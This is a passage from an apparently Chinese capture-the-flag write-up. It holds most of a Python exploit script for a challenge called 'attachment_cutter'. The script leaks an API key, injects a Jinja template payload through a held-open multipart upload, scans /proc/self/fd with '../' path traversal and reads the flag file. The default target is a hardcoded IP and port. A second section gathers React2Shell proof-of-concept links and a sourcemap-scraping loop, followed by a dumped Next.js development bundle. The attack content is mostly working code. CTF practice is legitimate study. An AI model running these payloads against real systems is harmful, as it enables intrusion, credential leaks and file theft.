raise_for_status
()

 
match
 
=
 
API_KEY_RE
.
search
(
response
.
text
)

 
if
 
not
 
match
:

 
raise
 
RuntimeError
(
f
"failed to leak API key: 
{
response
.
text
[:
200
]
!r}
"
)

 
return
 
match
.
group
(
1
)

def
 
build_large_multipart
(
boundary
:
 
str
,
 
injected_template
:
 
str
,
 
pad_size
:
 
int
)
 
->
 
bytes
:

 
parts
 
=
 
[

 
(

 
f
"--
{
boundary
}
\r\n
"

 
'Content-Disposition: form-data; name="text"
\r\n
'

 
"
\r\n
"

 
"x
\r\n
"

 
)
.
encode
(),

 
(

 
f
"--
{
boundary
}
\r\n
"

 
'Content-Disposition: form-data; name="client"
\r\n
'

 
"
\r\n
"

 
"foo
\r\n
"

 
)
.
encode
(),

 
(

 
f
"--
{
boundary
}
\r\n
"

 
'Content-Disposition: form-data; name="token"
\r\n
'

 
"
\r\n
"

 
"bar
\r\n
"

 
)
.
encode
(),

 
(

 
f
"--
{
boundary
}
\r\n
"

 
'Content-Disposition: form-data; name="blob"; filename="blob.txt"
\r\n
'

 
"Content-Type: text/plain
\r\n
"

 
"
\r\n
"

 
)
.
encode
(),

 
]

 
end
 
=
 
f
"
\r\n
--
{
boundary
}
--
\r\n
"
.
encode
()

 
return
 
b
""
.
join
(
parts
)
 
+
 
injected_template
.
encode
()
 
+
 
(
b
"A"
 
*
 
pad_size
)
 
+
 
end

def
 
hold_large_upload
(
host
:
 
str
,
 
port
:
 
int
,
 
body
:
 
bytes
,
 
boundary
:
 
str
,
 
hold_after
:
 
int
,
 
hold_seconds
:
 
float
)
 
->
 
Tuple
[
threading
.
Thread
,
 
dict
]:

 
state
 
=
 
{}

 
def
 
worker
()
 
->
 
None
:

 
try
:

 
sock
 
=
 
socket
.
create_connection
((
host
,
 
port
),
 
timeout
=
10
)

 
sock
.
settimeout
(
20
)

 
request
 
=
 
(

 
f
"POST /heartbeat HTTP/1.1
\r\n
"

 
f
"Host: 
{
host
}
:
{
port
}
\r\n
"

 
f
"Content-Type: multipart/form-data; boundary=
{
boundary
}
\r\n
"

 
f
"Content-Length: 
{
len
(
body
)
}
\r\n
"

 
"Connection: close
\r\n
"

 
"
\r\n
"

 
)
.
encode
()

 
sock
.
sendall
(
request
)

 
sock
.
sendall
(
body
[:
hold_after
])

 
state
[
"first_chunk_sent"
]
 
=
 
True

 
time
.
sleep
(
hold_seconds
)

 
sock
.
sendall
(
body
[
hold_after
:])

 
response
 
=
 
b
""

 
while
 
True
:

 
chunk
 
=
 
sock
.
recv
(
4096
)

 
if
 
not
 
chunk
:

 
break

 
response
 
+=
 
chunk

 
state
[
"response_head"
]
 
=
 
response
[:
200
]

 
sock
.
close
()

 
except
 
Exception
 
as
 
exc
:

 
state
[
"error"
]
 
=
 
repr
(
exc
)

 
thread
 
=
 
threading
.
Thread
(
target
=
worker
,
 
daemon
=
True
)

 
thread
.
start
()

 
return
 
thread
,
 
state

def
 
find_flag_filename
(
base_url
:
 
str
,
 
api_key
:
 
str
,
 
fd_start
:
 
int
,
 
fd_end
:
 
int
,
 
scan_rounds
:
 
int
)
 
->
 
Tuple
[
str
,
 
int
]:

 
headers
 
=
 
{
"Authorization"
:
 
api_key
}

 
for
 
_
 
in
 
range
(
scan_rounds
):

 
for
 
fd
 
in
 
range
(
fd_start
,
 
fd_end
 
+
 
1
):

 
try
:

 
response
 
=
 
requests
.
get
(

 
f
"
{
base_url
}
/admin"
,

 
headers
=
headers
,

 
params
=
{
"tmpl"
:
 
f
"../../../../proc/self/fd/
{
fd
}
"
},

 
timeout
=
1
,

 
)

 
except
 
requests
.
RequestException
:

 
continue

 
if
 
response
.
status_code
 
!=
 
200
:

 
continue

 
match
 
=
 
FLAG_FILE_RE
.
search
(
response
.
text
)

 
if
 
match
:

 
return
 
match
.
group
(
0
),
 
fd

 
time
.
sleep
(
0.02
)

 
raise
 
RuntimeError
(
"failed to find flag filename from proc fd scan"
)

def
 
read_flag
(
base_url
:
 
str
,
 
api_key
:
 
str
,
 
flag_file
:
 
str
)
 
->
 
str
:

 
response
 
=
 
requests
.
get
(

 
f
"
{
base_url
}
/admin"
,

 
headers
=
{
"Authorization"
:
 
api_key
},

 
params
=
{
"tmpl"
:
 
f
"/
{
flag_file
}
"
},

 
timeout
=
15
,

 
)

 
response
.
raise_for_status
()

 
match
 
=
 
FLAG_RE
.
search
(
response
.
text
)

 
if
 
not
 
match
:

 
raise
 
RuntimeError
(
f
"failed to extract flag: 
{
response
.
text
[:
200
]
!r}
"
)

 
return
 
match
.
group
(
1
)

def
 
parse_host_port
(
target
:
 
str
)
 
->
 
Tuple
[
str
,
 
int
,
 
str
]:

 
target
 
=
 
target
.
strip
()

 
if
 
target
.
startswith
(
"http://"
)
 
or
 
target
.
startswith
(
"https://"
):

 
base_url
 
=
 
target
.
rstrip
(
"/"
)

 
host_port
 
=
 
re
.
sub
(
r
"^https?://"
,
 
""
,
 
base_url
)

 
else
:

 
host_port
 
=
 
target

 
base_url
 
=
 
f
"http://
{
target
}
"

 
if
 
":"
 
not
 
in
 
host_port
:

 
raise
 
ValueError
(
"target must include host:port"
)

 
host
,
 
port_str
 
=
 
host_port
.
rsplit
(
":"
,
 
1
)

 
return
 
host
,
 
int
(
port_str
),
 
base_url

def
 
main
()
 
->
 
None
:

 
parser
 
=
 
argparse
.
ArgumentParser
(
description
=
"attachment_cutter exploit"
)

 
parser
.
add_argument
(

 
"target"
,

 
nargs
=
"?"
,

 
default
=
"223.6.249.127:54789"
,

 
help
=
"target in host:port or http://host:port format"
,

 
)

 
parser
.
add_argument
(
"--pad-size"
,
 
type
=
int
,
 
default
=
700000
,
 
help
=
"bytes appended after SSTI payload"
)

 
parser
.
add_argument
(
"--hold-after"
,
 
type
=
int
,
 
default
=
600000
,
 
help
=
"bytes to send before pausing"
)

 
parser
.
add_argument
(
"--hold-seconds"
,
 
type
=
float
,
 
default
=
10.0
,
 
help
=
"pause duration while scanning fds"
)

 
parser
.
add_argument
(
"--fd-start"
,
 
type
=
int
,
 
default
=
4
,
 
help
=
"start fd to scan"
)

 
parser
.
add_argument
(
"--fd-end"
,
 
type
=
int
,
 
default
=
20
,
 
help
=
"end fd to scan"
)

 
parser
.
add_argument
(
"--scan-rounds"
,
 
type
=
int
,
 
default
=
400
,
 
help
=
"how many scan loops to run"
)

 
args
 
=
 
parser
.
parse_args
()

 
host
,
 
port
,
 
base_url
 
=
 
parse_host_port
(
args
.
target
)

 
print
(
f
"[*] Target: 
{
base_url
}
"
)

 
api_key
 
=
 
leak_api_key
(
base_url
)

 
print
(
f
"[+] API key: 
{
api_key
}
"
)

 
boundary
 
=
 
"----codexpoc7MA4YWxkTrZu0gW"

 
injected_template
 
=
 
"{{ cycler.__init__.__globals__.os.listdir('/') }}
\n
"

 
body
 
=
 
build_large_multipart
(
boundary
,
 
injected_template
,
 
args
.
pad_size
)

 
upload_thread
,
 
upload_state
 
=
 
hold_large_upload
(

 
host
=
host
,

 
port
=
port
,

 
body
=
body
,

 
boundary
=
boundary
,

 
hold_after
=
args
.
hold_after
,

 
hold_seconds
=
args
.
hold_seconds
,

 
)

 
wait_until
 
=
 
time
.
time
()
 
+
 
5

 
while
 
not
 
upload_state
.
get
(
"first_chunk_sent"
):

 
if
 
time
.
time
()
 
>
 
wait_until
:

 
raise
 
RuntimeError
(
f
"upload did not start: 
{
upload_state
}
"
)

 
time
.
sleep
(
0.05
)

 
print
(
"[*] Large multipart upload in progress, scanning /proc/self/fd/* ..."
)

 
flag_file
,
 
hit_fd
 
=
 
find_flag_filename
(

 
base_url
=
base_url
,

 
api_key
=
api_key
,

 
fd_start
=
args
.
fd_start
,

 
fd_end
=
args
.
fd_end
,

 
scan_rounds
=
args
.
scan_rounds
,

 
)

 
print
(
f
"[+] Flag file: 
{
flag_file
}
 (via fd 
{
hit_fd
}
)"
)

 
flag
 
=
 
read_flag
(
base_url
,
 
api_key
,
 
flag_file
)

 
print
(
f
"[+] Flag: 
{
flag
}
"
)

 
upload_thread
.
join
(
timeout
=
1
)

 
if
 
upload_state
.
get
(
"error"
):

 
print
(
f
"[!] Upload thread error after success: 
{
upload_state
[
'error'
]
}
"
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()

# python3 exp.py 223.6.249.127:54789
```

## next-challenge

sourcemap 没有关，下载源码之后分析，在此之前，可以找一些文章看看，比如 vercel 之前的百万悬赏

https://vercel.com/blog/our-million-dollar-hacker-challenge-for-react2shell

https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc

看了绕过方法之后，收集代码 https://github.com/denandz/sourcemapper

```
for
 url in 
\

 
"http://223.6.249.127:44120/_next/static/chunks/webpack.js"
 
\

 
"http://223.6.249.127:44120/_next/static/chunks/main-app.js"
 
\

 
"http://223.6.249.127:44120/_next/static/chunks/app-pages-internals.js"
 
\

 
"http://223.6.249.127:44120/_next/static/chunks/app/page.js"
;
 
\

do
 
\

 
echo
 
"[*] 正在抓取并还原: 
${
url
}
.map"
;
 
\

 sourcemapper -url 
"
${
url
}
.map"
 -output ./react-source
;
 
\

done
```

下载失败，访问 http://223.6.249.127:44120/_next/static/chunks/app/page.js

```
/*

 * ATTENTION: An "eval-source-map" devtool has been used.

 * This devtool is neither made for production nor for readable output files.

 * It uses "eval()" calls to create a separate source file with attached SourceMaps in the browser devtools.

 * If you are trying to read the output file, select a different devtool (https://webpack.js.org/configuration/devtool/)

 * or disable the default devtool with "devtool: false".

 * If you are looking for production-ready output files, see mode: "production" (https://webpack.js.org/configuration/mode/).

 */

(
self
[
"webpackChunk_N_E"
]
 
=
 
self
[
"webpackChunk_N_E"
]
 
||
 
[]).
push
([[
"app/page"
],{

/***/
 
"(app-pages-browser)/./app/actions.ts"
:

/*!************************!*\

 !*** ./app/actions.ts ***!

 \************************/

/***/
 
((
module
,
 
__webpack_exports__
,
 
__webpack_require__
)
 
=>
 
{

"use strict"
;

eval
(
__webpack_require__
.
ts
(
"__webpack_require__.r(__webpack_exports__);\n/* harmony export */ __webpack_require__.d(__webpack_exports__, {\n/* harmony export */ GetSource: () => (/* binding */ GetSource),\n/* harmony export */ Hello: () => (/* binding */ Hello)\n/* harmony export */ });\n/* harmony import */ var private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! private-next-rsc-action-client-wrapper */ \"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/build/webpack/loaders/next-flight-loader/action-client-wrapper.js\");\n/* harmony import */ var private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0___default = /*#__PURE__*/__webpack_require__.n(private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__);\n/* __next_internal_action_entry_do_not_use__ {\"0061d52a916691f7ef6c508d051caa869cef8f1e77\":\"GetSource\",\"40f2bfd3d45a7afb70da6568f7a4478c45fe1e4ab5\":\"Hello\"} */ \nvar Hello = /*#__PURE__*/ (0,private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.createServerReference)(\"40f2bfd3d45a7afb70da6568f7a4478c45fe1e4ab5\", private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.callServer, void 0, private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.findSourceMapURL, \"Hello\");\nvar GetSource = /*#__PURE__*/ (0,private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.createServerReference)(\"0061d52a916691f7ef6c508d051caa869cef8f1e77\", private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.callServer, void 0, private_next_rsc_action_client_wrapper__WEBPACK_IMPORTED_MODULE_0__.findSourceMapURL, \"GetSource\");\n\n\n;\n // Wrapped in an IIFE to avoid polluting the global scope\n ;\n (function () {\n var _a, _b;\n // Legacy CSS implementations will `eval` browser code in a Node.js context\n // to extract CSS. For backwards compatibility, we need to check we're in a\n // browser context before continuing.\n if (typeof self !== 'undefined' &&\n // No-JS mode does not inject these helpers:\n '$RefreshHelpers$' in self) {\n // @ts-ignore __webpack_module__ is global\n var currentExports = module.exports;\n // @ts-ignore __webpack_module__ is global\n var prevSignature = (_b = (_a = module.hot.data) === null || _a === void 0 ? void 0 : _a.prevSignature) !== null && _b !== void 0 ? _b : null;\n // This cannot happen in MainTemplate because the exports mismatch between\n // templating and execution.\n self.$RefreshHelpers$.registerExportsForReactRefresh(currentExports, module.id);\n // A module can be accepted automatically based on its exports, e.g. when\n // it is a Refresh Boundary.\n if (self.$RefreshHelpers$.isReactRefreshBoundary(currentExports)) {\n // Save the previous exports signature on update so we can compare the boundary\n // signatures. We avoid saving exports themselves since it causes memory leaks (https://github.com/vercel/next.js/pull/53797)\n module.hot.dispose(function (data) {\n data.prevSignature =\n self.$RefreshHelpers$.getRefreshBoundarySignature(currentExports);\n });\n // Unconditionally accept an update to this module, we'll check if it's\n // still a Refresh Boundary later.\n // @ts-ignore importMeta is replaced in the loader\n module.hot.accept();\n // This field is set when the previous version of this module was a\n // Refresh Boundary, letting us know we need to check for invalidation or\n // enqueue an update.\n if (prevSignature !== null) {\n // A boundary can become ineligible if its exports are incompatible\n // with the previous exports.\n //\n // For example, if you add/remove/change exports, we'll want to\n // re-execute the importing modules, and force those components to\n // re-render. Similarly, if you convert a class component to a\n // function, we want to invalidate the boundary.\n if (self.$RefreshHelpers$.shouldInvalidateReactRefreshBoundary(prevSignature, self.$RefreshHelpers$.getRefreshBoundarySignature(currentExports))) {\n module.hot.invalidate();\n }\n else {\n self.$RefreshHelpers$.scheduleUpdate();\n }\n }\n }\n else {\n // Since we just executed the code for the module, it's possible that the\n // new exports made it ineligible for being a boundary.\n // We only care about the case when we were _previously_ a boundary,\n // because we already accepted this update (accidental side effect).\n var isNoLongerABoundary = prevSignature !== null;\n if (isNoLongerABoundary) {\n module.hot.invalidate();\n }\n }\n }\n })();\n//# sourceURL=[module]\n//# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJmaWxlIjoiKGFwcC1wYWdlcy1icm93c2VyKS8uL2FwcC9hY3Rpb25zLnRzIiwibWFwcGluZ3MiOiI7Ozs7Ozs7O0lBQ3NCQSxzQkFBQUEsNkZBQUFBLCtDQUFBQSw4RUFBQUEsVUFBQUEsb0ZBQUFBO0lBSUFDLDBCQUFBQSw2RkFBQUEsK0NBQUFBLDhFQUFBQSxVQUFBQSxvRkFBQUEiLCJzb3VyY2VzIjpbIi9hcHAvYXBwL2FjdGlvbnMudHMiXSwic291cmNlc0NvbnRlbnQiOlsiJ3VzZSBzZXJ2ZXInXG5leHBvcnQgYXN5bmMgZnVuY3Rpb24gSGVsbG8oaW5wdXQ6IHN0cmluZyk6IFByb21pc2U8c3RyaW5nPiB7XG4gIHJldHVybiBgaGVsbG8gJHtpbnB1dH0hYDtcbn1cblxuZXhwb3J0IGFzeW5jIGZ1bmN0aW9uIEdldFNvdXJjZSgpOiBQcm9taXNlPHN0cmluZz4ge1xuICAvLyByZWFkIC9zb3VyY2UtMzUyN2M4NGQtMmVjYy00Yzc2LTlkODMtN2U4MzEzOGMxOWE4LnppcFxuICByZXR1cm4gXCJcIjtcbn0iXSwibmFtZXMiOlsiSGVsbG8iLCJHZXRTb3VyY2UiXSwiaWdub3JlTGlzdCI6W10sInNvdXJjZVJvb3QiOiIifQ==\n//# sourceURL=webpack-internal:///(app-pages-browser)/./app/actions.ts\n"
));

/***/
 
}),

/***/
 
"(app-pages-browser)/./app/page.tsx"
:

/*!**********************!*\

 !*** ./app/page.tsx ***!

 \**********************/

/***/
 
((
module
,
 
__webpack_exports__
,
 
__webpack_require__
)
 
=>
 
{

"use strict"
;

eval
(
__webpack_require__
.
ts
(
"__webpack_require__.r(__webpack_exports__);\n/* harmony export */ __webpack_require__.d(__webpack_exports__, {\n/* harmony export */ \"default\": () => (/* binding */ Home)\n/* harmony export */ });\n/* harmony import */ var react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! react/jsx-dev-runtime */ \"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/jsx-dev-runtime.js\");\n/* harmony import */ var react__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! react */ \"(app-pages-browser)/./node_modules/.pnpm/next@16.0.6_@babel+core@7.28.5_react-dom@19.2.0_react@19.2.0__react@19.2.0/node_modules/next/dist/compiled/react/index.js\");\n/* harmony import */ var react__WEBPACK_IMPORTED_MODULE_1___default = /*#__PURE__*/__webpack_require__.n(react__WEBPACK_IMPORTED_MODULE_1__);\n/* harmony import */ var _actions__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ./actions */ \"(app-pages-browser)/./app/actions.ts\");\n/* __next_internal_client_entry_do_not_use__ default auto */ \nvar _s = $RefreshSig$();\n\n\nfunction Home() {\n _s();\n const [input, setInput] = (0,react__WEBPACK_IMPORTED_MODULE_1__.useState)('');\n const [result, setResult] = (0,react__WEBPACK_IMPORTED_MODULE_1__.useState)('');\n const [loading, setLoading] = (0,react__WEBPACK_IMPORTED_MODULE_1__.useState)(false);\n async function handleSubmit(e) {\n e.preventDefault();\n setLoading(true);\n try {\n const output = await (0,_actions__WEBPACK_IMPORTED_MODULE_2__.Hello)(input);\n setResult(output);\n } catch (error) {\n setResult('Error: ' + (error instanceof Error ? error.message : 'Unknown error'));\n } finally{\n setLoading(false);\n }\n }\n return /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"div\", {\n className: \"flex min-h-screen items-center justify-center bg-zinc-50 font-sans dark:bg-black\",\n children: /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"main\", {\n className: \"flex min-h-screen w-full max-w-3xl flex-col items-center justify-center py-32 px-16 bg-white dark:bg-black\",\n children: /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"div\", {\n className: \"flex flex-col items-center gap-8 text-center w-full max-w-md\",\n children: [\n /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"h1\", {\n className: \"text-3xl font-semibold leading-10 tracking-tight text-black dark:text-zinc-50\",\n children: \"Welcome to the challenge\"\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 28,\n columnNumber: 11\n }, this),\n /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"form\", {\n onSubmit: handleSubmit,\n className: \"w-full flex flex-col gap-4\",\n children: [\n /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"div\", {\n className: \"flex flex-col gap-2\",\n children: /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"input\", {\n id: \"input\",\n type: \"text\",\n value: input,\n onChange: (e)=>setInput(e.target.value),\n placeholder: \"What's your name?\",\n className: \"w-full px-4 py-3 rounded-lg border border-zinc-300 dark:border-zinc-700 bg-white dark:bg-zinc-900 text-black dark:text-zinc-50 focus:outline-none focus:ring-2 focus:ring-zinc-500 dark:focus:ring-zinc-400\",\n disabled: loading\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 34,\n columnNumber: 15\n }, this)\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 33,\n columnNumber: 13\n }, this),\n /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"button\", {\n type: \"submit\",\n disabled: loading || !input.trim(),\n className: \"w-full h-12 rounded-full bg-foreground px-5 text-background transition-colors hover:bg-[#383838] dark:hover:bg-[#ccc] disabled:opacity-50 disabled:cursor-not-allowed font-medium\",\n children: loading ? 'Processing...' : 'Submit'\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 45,\n columnNumber: 13\n }, this)\n ]\n }, void 0, true, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 32,\n columnNumber: 11\n }, this),\n result && /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"div\", {\n className: \"w-full mt-4 p-4 rounded-lg bg-zinc-100 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700\",\n children: /*#__PURE__*/ (0,react_jsx_dev_runtime__WEBPACK_IMPORTED_MODULE_0__.jsxDEV)(\"p\", {\n className: \"text-lg font-mono text-black dark:text-zinc-50 break-all\",\n children: result\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 56,\n columnNumber: 15\n }, this)\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 55,\n columnNumber: 13\n }, this)\n ]\n }, void 0, true, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 27,\n columnNumber: 9\n }, this)\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 26,\n columnNumber: 7\n }, this)\n }, void 0, false, {\n fileName: \"/app/app/page.tsx\",\n lineNumber: 25,\n columnNumber: 5\n }, this);\n}\n_s(Home, \"z8pJX7+ZVkub4UTWO73Y8Nx7lNY=\");\n_c = Home;\nvar _c;\n$RefreshReg$(_c, \"Home\");\n\n\n;\n // Wrapped in an IIFE to avoid polluting the global scope\n ;\n (function () {\n var _a, _b;\n // Legacy CSS implementations will `eval` browser code in a Node.js context\n // to extract CSS. For backwards compatibility, we need to check we're in a\n // browser context before continuing.\n if (typeof self !== 'undefined' &&\n // No-JS mode does not inject these helpers:\n '$RefreshHelpers$' in self) {\n // @ts-ignore __webpack_module__ is global\n var currentExports = module.exports;\n // @ts-ignore __webpack_module__ is global\n var prevSignature = (_b = (_a = module.hot.data) === null || _a === void 0 ? void 0 : _a.prevSignature) !== null && _b !== void 0 ? _b : null;\n // This cannot happen in MainTemplate because the exports mismatch between\n // templating and execution.\n self.$RefreshHelpers$.registerExportsForReactRefresh(currentExports, module.id);\n // A module can be accepted automatically based on its exports, e.g. when\n // it is a Refresh Boundary.\n if (self.$RefreshHelpers$.isReactRefreshBoundary(currentExports)) {\n // Save the previous exports signature on update so we can compare the boundary\n // signatures. We avoid saving exports themselves since it causes memory leaks (https://github.com/vercel/next.js/pull/53797)\n module.hot.dispose(function (data) {\n data.prevSignature =\n self.$RefreshHelpers$.getRefreshBoundarySignature(currentExports);\n });\n // Unconditionally accept an update to this module, we'll check if it's\n // still a Refresh Boundary later.\n // @ts-ignore importMeta is replaced in the loader\n module.hot.accept();\n // This field is set when the previous version of this module was a\n // Refresh Boundary, letting us know we need to check for invalidation or\n // enqueue an update.\n if (prevSignature !== null) {\n // A boundary can become ineligible if its exports are incompatible\n // with the previous exports.\n //\n // For example, if you add/remove/change exports, we'll want to\n // re-execute the importing modules, and force those components to\n // re-render. Similarly, if you convert a class component to a\n // function, we want to invalidate the boundary.\n if (self.$RefreshHelpers$.shouldInvalidateReactRefreshBoundary(prevSignature, self.$RefreshHelpers$.getRefreshBoundarySignature(currentExports))) {\n module.hot.invalidate();\n }\n else {\n self.$RefreshHelpers$.scheduleUpdate();\n }\n }\n }\n else {\n // Since we just executed the code for the module, it's possible that the\n // new exports made it ineligible for being a boundary.\n // We only care about the case when we were _previously_ a boundary,\n // because we already accepted this update (accidental side effect).\n var isNoLongerABoundary = prevSignature !== null;\n if (isNoLongerABoundary) {\n module.hot.invalidate();\n }\n }\n }\n })();\n//# sourceURL=[module]\n//# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJmaWxlIjoiKGFwcC1wYWdlcy1icm93c2VyKS8uL2FwcC9wYWdlLnRzeCIsIm1hcHBpbmdzIjoiOzs7Ozs7Ozs7O0FBRWlDO0FBQ0M7QUFFbkIsU0FBU0U7O0lBQ3RCLE1BQU0sQ0FBQ0MsT0FBT0MsU0FBUyxHQUFHSiwrQ0FBUUEsQ0FBQztJQUNuQyxNQUFNLENBQUNLLFFBQVFDLFVBQVUsR0FBR04sK0NBQVFBLENBQUM7SUFDckMsTUFBTSxDQUFDTyxTQUFTQyxXQUFXLEdBQUdSLCtDQUFRQSxDQUFDO0lBRXZDLGVBQWVTLGFBQWFDLENBQW1DO1FBQzdEQSxFQUFFQyxjQUFjO1FBQ2hCSCxXQUFXO1FBQ1gsSUFBSTtZQUNGLE1BQU1JLFNBQVMsTUFBTVgsK0NBQUtBLENBQUNFO1lBQzNCRyxVQUFVTTtRQUNaLEVBQUUsT0FBT0MsT0FBTztZQUNkUCxVQUFVLFlBQWFPLENBQUFBLGlCQUFpQkMsUUFBUUQsTUFBTUUsT0FBTyxHQUFHLGVBQWM7UUFDaEYsU0FBVTtZQUNSUCxXQUFXO1FBQ2I7SUFDRjtJQUVBLHFCQUNFLDhEQUFDUTtRQUFJQyxXQUFVO2tCQUNiLDRFQUFDQztZQUFLRCxXQUFVO3NCQUNkLDRFQUFDRDtnQkFBSUMsV0FBVTs7a0NBQ2IsOERBQUNFO3dCQUFHRixXQUFVO2tDQUFnRjs7Ozs7O2tDQUk5Riw4REFBQ0c7d0JBQUtDLFVBQVVaO3dCQUFjUSxXQUFVOzswQ0FDdEMsOERBQUNEO2dDQUFJQyxXQUFVOzBDQUNiLDRFQUFDZDtvQ0FDQ21CLElBQUc7b0NBQ0hDLE1BQUs7b0NBQ0xDLE9BQU9yQjtvQ0FDUHNCLFVBQVUsQ0FBQ2YsSUFBTU4sU0FBU00sRUFBRWdCLE1BQU0sQ0FBQ0YsS0FBSztvQ0FDeENHLGFBQVk7b0NBQ1pWLFdBQVU7b0NBQ1ZXLFVBQVVyQjs7Ozs7Ozs7Ozs7MENBSWQsOERBQUNzQjtnQ0FDQ04sTUFBSztnQ0FDTEssVUFBVXJCLFdBQVcsQ0FBQ0osTUFBTTJCLElBQUk7Z0NBQ2hDYixXQUFVOzBDQUVUVixVQUFVLGtCQUFrQjs7Ozs7Ozs7Ozs7O29CQUloQ0Ysd0JBQ0MsOERBQUNXO3dCQUFJQyxXQUFVO2tDQUNiLDRFQUFDYzs0QkFBRWQsV0FBVTtzQ0FBNERaOzs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7QUFPdkY7R0F6RHdCSDtLQUFBQSIsInNvdXJjZXMiOlsiL2FwcC9hcHAvcGFnZS50c3giXSwic291cmNlc0NvbnRlbnQiOlsiJ3VzZSBjbGllbnQnXG5cbmltcG9ydCB7IHVzZVN0YXRlIH0gZnJvbSAncmVhY3QnO1xuaW1wb3J0IHsgSGVsbG8gfSBmcm9tICcuL2FjdGlvbnMnO1xuXG5leHBvcnQgZGVmYXVsdCBmdW5jdGlvbiBIb21lKCkge1xuICBjb25zdCBbaW5wdXQsIHNldElucHV0XSA9IHVzZVN0YXRlKCcnKTtcbiAgY29uc3QgW3Jlc3VsdCwgc2V0UmVzdWx0XSA9IHVzZVN0YXRlKCcnKTtcbiAgY29uc3QgW2xvYWRpbmcsIHNldExvYWRpbmddID0gdXNlU3RhdGUoZmFsc2UpO1xuXG4gIGFzeW5jIGZ1bmN0aW9uIGhhbmRsZVN1Ym1pdChlOiBSZWFjdC5Gb3JtRXZlbnQ8SFRNTEZvcm1FbGVtZW50Pikge1xuICAgIGUucHJldmVudERlZmF1bHQoKTtcbiAgICBzZXRMb2FkaW5nKHRydWUpO1xuICAgIHRyeSB7XG4gICAgICBjb25zdCBvdXRwdXQgPSBhd2FpdCBIZWxsbyhpbnB1dCk7XG4gICAgICBzZXRSZXN1bHQob3V0cHV0KTtcbiAgICB9IGNhdGNoIChlcnJvcikge1xuICAgICAgc2V0UmVzdWx0KCdFcnJvcjogJyArIChlcnJvciBpbnN0YW5jZW9mIEVycm9yID8gZXJyb3IubWVzc2FnZSA6ICdVbmtub3duIGVycm9yJykpO1xuICAgIH0gZmluYWxseSB7XG4gICAgICBzZXRMb2FkaW5nKGZhbHNlKTtcbiAgICB9XG4gIH1cblxuICByZXR1cm4gKFxuICAgIDxkaXYgY2xhc3NOYW1lPVwiZmxleCBtaW4taC1zY3JlZW4gaXRlbXMtY2VudGVyIGp1c3RpZnktY2VudGVyIGJnLXppbmMtNTAgZm9udC1zYW5zIGRhcms6YmctYmxhY2tcIj5cbiAgICAgIDxtYWluIGNsYXNzTmFtZT1cImZsZXggbWluLWgtc2NyZWVuIHctZnVsbCBtYXgtdy0zeGwgZmxleC1jb2wgaXRlbXMtY2VudGVyIGp1c3RpZnktY2VudGVyIHB5LTMyIHB4LTE2IGJnLXdoaXRlIGRhcms6YmctYmxhY2tcIj5cbiAgICAgICAgPGRpdiBjbGFzc05hbWU9XCJmbGV4IGZsZXgtY29sIGl0ZW1zLWNlbnRlciBnYXAtOCB0ZXh0LWNlbnRlciB3LWZ1bGwgbWF4LXctbWRcIj5cbiAgICAgICAgICA8aDEgY2xhc3NOYW1lPVwidGV4dC0zeGwgZm9udC1zZW1pYm9sZCBsZWFkaW5nLTEwIHRyYWNraW5nLXRpZ2h0IHRleHQtYmxhY2sgZGFyazp0ZXh0LXppbmMtNTBcIj5cbiAgICAgICAgICAgIFdlbGNvbWUgdG8gdGhlIGNoYWxsZW5nZVxuICAgICAgICAgIDwvaDE+XG4gICAgICAgICAgXG4gICAgICAgICAgPGZvcm0gb25TdWJtaXQ9e2hhbmRsZVN1Ym1pdH0gY2xhc3NOYW1lPVwidy1mdWxsIGZsZXggZmxleC1jb2wgZ2